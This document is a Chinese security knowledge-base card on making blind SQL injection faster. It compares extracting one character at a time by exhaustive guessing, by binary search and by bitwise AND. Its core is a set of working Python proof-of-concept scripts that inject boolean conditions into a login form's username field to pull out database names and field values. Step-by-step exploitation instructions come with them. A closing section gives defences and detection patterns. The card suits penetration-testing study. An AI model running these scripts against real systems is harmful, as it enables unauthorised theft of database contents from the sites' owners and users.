---
id: web-generic-sqli-blind-char-extraction-binary-bitwise-efficiency
title: SQL 盲注逐字符猜解效率优化：二分法与按位与约 7 次请求/字符，替代遍历法约 46 次
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-blind-char-extraction-binary-search-bitwise-efficiency
tags:
- sqli
- blind
- boolean-blind
- time-blind
- binary-search
- bitwise
- efficiency
- python
- mysql
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1193
  verified_at: '2026-12-13T22:41:27+08:00'
  notes: 已对照原文全文与6张图片核对：遍历/二分/按位与三种脚本（0x1f-0x7f 二分、range(7) 按位与、302 判定、spend_time 计时）及 207s/14s/15s 实测耗时与正文一致；46 次/6.6 次/7 次的理论推导准确。卡片已去除原文目标 IP、练习平台名与提取结果串，PoC 用 target/database() 泛化，合规。dedup 仅自身 duplicate，最近的位运算移位并行卡为不同实现，保留
url: /docs/web/generic/sqli/web-generic-sqli-blind-char-extraction-binary-bitwise-efficiency/
draft: false
kb_aliases:
- 盲注二分法
- 盲注按位与
- 盲注遍历法
- 盲注效率优化
- ascii 位运算盲注
- binary search blind sqli
---

## 一句话结论

盲注逐字符猜解时，遍历可打印字符平均需要约 46 次请求/字符，二分法约 6.6 次，按位与固定 7 次（只算低 7 位）；由于 HTTP 请求耗时远大于本地运算，同样的数据用二分法或按位与提取能把总时间从分钟级降到十几秒级，遇到盲注应优先用这两种策略而不是逐字符遍历。

## 原理

- 盲注的 oracle（布尔真假或时间差）每次请求只能提供约 1 bit 的判断信息，提取一个字符的请求次数直接决定总耗时；本地计算几乎免费，因此策略目标是最小化请求数。
- 遍历法：对 n 个可打印字符逐个比较，命中位置均匀分布时平均比较次数 `(n+1)/2`；可打印字符集取 91 个时约 46 次/字符。
- 二分法：可打印 ASCII 大致在 0x20-0x7f（约 95 个值），每次用 `ascii(substr((子查询),i,1)) < mid` 判断中值，可排除一半区间，`log2(95) ≈ 6.6` 次/字符。终止条件收敛到单个值；判断方向要与 oracle 一致（真值收缩右界或左界，按目标信号调整）。
- 按位与：一个字节 8 bit，可打印字符 < 0x7f，最高位为 0，只需对 1、2、4、8、16、32、64 依次做 `ascii(substr(...)) & (2^k)` 判定，命中的位累加即得字符值，固定 7 次/字符；若字符集含 0x7f 以上或二进制数据，需要补 128 位（8 次）。
- 原文在同一盲注目标上实测：遍历法约 207 秒、二分法约 14 秒、按位与约 15 秒，提取结果一致；绝对时间受网络影响，但量级与理论请求次数吻合。
- 长度未知时先用 `length()` 做二分定长（另一层二分），再逐字符提取；时间盲注把 oracle 换成响应时长即可复用同一套策略。

## 触发条件

- 存在布尔盲注或时间盲注，且 oracle 判定稳定（页面内容/状态码/响应时长可区分真假）。
- 注入点支持 `ascii()`、`substr()`（或同义函数）与比较/位运算，且未被过滤。
- 需要脚本化批量提取，HTTP 请求开销是主要成本。

## 利用步骤

1. 确认注入与 oracle 方向：先发一个恒真、一个恒假的条件，记录响应差异（内容长度、状态码或耗时）。
2. 若长度未知，用 `length((子查询)) < mid` 二分确定长度。
3. 逐字符二分：对第 i 个字符，`left=0x1f`、`right=0x7f`，取 `mid=(left+right)//2`，发送 `ascii(substr((子查询),i,1)) < mid`；按 oracle 结果收缩区间，收敛后得到字符值。
4. 逐字符按位与：对 k=0..6 发送 `ascii(substr((子查询),i,1)) & 2^k`，为真则累加 2^k，7 次得到字符。
5. 遇到空格（0x20）或 0 值说明字符串结束；把子查询从 `database()` 扩展到表名、列名与字段值。

## PoC

二分法逐字符提取（oracle 用状态码示意，按实际目标调整）：

```python
import requests

URL, PARAM = "http://target/login.php", "username"

def oracle(cond):
    payload = f"a' or 1 and {cond} -- "
    r = requests.post(URL, data={PARAM: payload, "password": "x"}, allow_redirects=False)
    return r.status_code == 302          # 真值信号，按目标实际响应调整

def extract(expr, max_len=32):
    out = ""
    for i in range(1, max_len + 1):
        left, right = 0x1f, 0x7f
        while left < right:
            mid = (left + right) // 2
            if oracle(f"ascii(substr(({expr}),{i},1)) < {mid}"):
                right = mid
            else:
                left = mid + 1
        if left <= 0x20:
            break
        out += chr(left)
        print(out)
    return out

print(extract("select database()"))
```

按位与逐字符提取（固定 7 次/字符）：

```python
def extract_bitwise(expr, max_len=32):
    out = ""
    for i in range(1, max_len + 1):
        v = 0
        for k in range(7):               # 可打印字符最高位为 0，7 位即可
            if oracle(f"ascii(substr(({expr}),{i},1)) & {2 ** k}"):
                v += 2 ** k
        if v == 0:
            break
        out += chr(v)
    return out
```

## 变体与关联

- 关联：[[web-generic-sqli-boolean-blind-length-substr-intruder]]（标准布尔盲注流程：length 二分定长 + substr 逐字符 + Intruder；本卡专注逐字符策略选择与请求次数优化）。
- 关联：[[web-generic-sqli-boolean-blind-true-conditional-timeout-exception-oracle-binary-search]]（异常/超时 oracle 下的二分实现，可与本卡策略叠加）。
- 变体：时间盲注把 oracle 换成响应时长判定，策略与请求次数不变。
- 变体：字符集含 0x7f 以上或二进制数据时，按位与需补 128 位（8 次/字符），仍优于遍历。
- 变体：已知字符集更小（如纯十六进制、纯小写字母）时，二分法请求数进一步下降。

## 检测与防御

- 防御：参数化查询/预编译，禁止拼接 SQL；对查询结果与页面渲染设置上限，避免真假条件产生可区分信号。
- 防御：对单参数高频请求限速、启用 WAF 频率规则，抬高盲注的请求成本。
- 检测：短时间对同一参数的大量串行请求；请求中出现 `ascii(substr`、`substr((select`、位运算 `&`、`length((select` 等模式；响应长度或耗时呈二分/位探测的规律性变化。
